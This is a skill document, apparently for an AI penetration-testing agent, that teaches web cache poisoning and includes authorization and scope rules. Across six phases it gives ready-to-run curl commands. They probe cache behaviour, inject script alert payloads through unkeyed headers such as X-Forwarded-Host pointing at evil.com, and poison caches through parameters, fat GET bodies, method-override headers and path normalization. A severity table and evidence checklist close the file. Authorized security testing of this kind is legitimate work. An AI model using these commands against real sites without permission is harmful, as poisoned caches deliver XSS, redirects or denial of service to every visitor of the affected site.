---
name: attack-cache-poison
description: "Web cache poisoning — unkeyed header/parameter injection to serve malicious content to all users"
license: AGPL-3.0-only
compatibility: "ARTEX adapted from CyberStrike"
---

> **ARTEX adaptation notice.** Adapted from CyberStrike's skill `attack-cache-poison`
> (`.cyberstrike/skill/attack-cache-poison/SKILL.md`, upstream commit `3687711a904bc931c1bdd8fe50c456c1133db1fd`). Source: https://github.com/CyberStrikeus/CyberStrike
> (AGPL-3.0-only; Copyright (C) 2026 Cyberstrike <https://cyberstrike.io/>). Changes: frontmatter reduced to
> fields ARTEX parses; ARTEX operating rules and provenance added; CyberStrike-only
> tool references are rewritten or flagged for review. See `../ATTRIBUTION-cyberstrike.md`.
>
> **ARTEX operating rules (override the source where they conflict)**
> - Stay inside the task's authorized scope and declared targets. Route requests
>   through the task's recording proxy/egress controls; respect the task noise
>   profile, impact budget and approval gates.
> - Use the ARTEX tools actually bound to you (`traffic_search`, `traffic_get`,
>   `diff_identity`, `record_fact`, `record_coverage`, `report_finding`,
>   `bind_finding_traffic`, `insert_assets`, `dnslog`, `Skill`, ...) and binaries
>   present in the executor image. If a tool named below is absent, say so and
>   use the closest bound ARTEX tool instead of inventing one.
> - A lead is not a finding. Report only reproduced impact, bound to real recorded
>   traffic (`traffic_refs` with `baseline` and `proof` roles) and verbatim
>   `evidence_quotes`; `prove_goal` fails closed without verified evidence.
> - Out-of-band testing uses only the operator-configured `dnslog` platform; never
>   public interactsh/request-bin services. Do not run destructive or
>   denial-of-service tests outside the written impact budget.

# Web Cache Poisoning

## Objective

Inject malicious content into cached responses via unkeyed inputs (headers, parameters) so that subsequent users receive the poisoned response.

## Testing Methodology

### Phase 1: Identify Cache Behavior

```bash
# Check cache headers
curl -s -D- https://TARGET/ | grep -i "x-cache\|age\|cache-control\|cf-cache\|x-varnish"

# Identify cache key components (vary header)
curl -s -D- https://TARGET/ | grep -i "vary"
```

### Phase 2: Find Unkeyed Inputs

Test headers that are reflected in response but NOT part of cache key:

```bash
# X-Forwarded-Host
curl -s https://TARGET/ -H "X-Forwarded-Host: evil.com" | grep "evil.com"

# X-Forwarded-Scheme
curl -s https://TARGET/ -H "X-Forwarded-Scheme: nothttps" | grep "redirect"

# X-Original-URL / X-Rewrite-URL
curl -s https://TARGET/ -H "X-Original-URL: /admin"

# Custom headers
curl -s https://TARGET/ -H "X-Forwarded-Port: 1234"
```

### Phase 3: Cache Poisoning via Unkeyed Header

```bash
# Poison with XSS payload
curl -s https://TARGET/ \
  -H "X-Forwarded-Host: evil.com\"><script>alert(1)</script>"

# Wait for cache to store, then verify
curl -s https://TARGET/ | grep "alert(1)"
```

### Phase 4: Unkeyed Parameter Poisoning

```bash
# Find parameters not in cache key
curl -s "https://TARGET/?cb=123" -D- | grep "x-cache"
curl -s "https://TARGET/?utm_source=evil" | grep "evil"

# Reflected unkeyed parameter → stored XSS
curl -s "https://TARGET/?evil=<script>alert(1)</script>"
```

### Phase 5: Fat GET / POST-based Poisoning

```bash
# Fat GET — body in GET request
curl -s https://TARGET/ -X GET -d "param=<script>alert(1)</script>"

# POST → GET cache confusion
curl -s https://TARGET/ -X POST \
  -H "X-HTTP-Method-Override: GET" \
  -d "param=evil"
```

### Phase 6: Cache Key Normalization

```bash
# Path normalization differences
curl -s "https://TARGET/path/../admin"
curl -s "https://TARGET/PATH" vs "https://TARGET/path"
curl -s "https://TARGET/path;.js"
```

## What Constitutes a Finding

| Finding | Severity |
|---------|----------|
| Cached XSS payload served to other users | Critical (P1) |
| Cached redirect to attacker domain | High (P2) |
| Denial of service via cache poisoning (error page cached) | Medium (P3) |
| Unkeyed header reflected (no cache impact proven) | Low (P4) |

## Evidence Requirements

- Unkeyed input identified (header or parameter)
- Response showing injected content
- Cache headers proving response was cached (X-Cache: HIT, Age > 0)
- Second request (clean) still receiving poisoned content
- Impact: XSS, redirect, or DoS

## References

- [PortSwigger: Web Cache Poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [James Kettle: Practical Web Cache Poisoning](https://portswigger.net/research/practical-web-cache-poisoning)
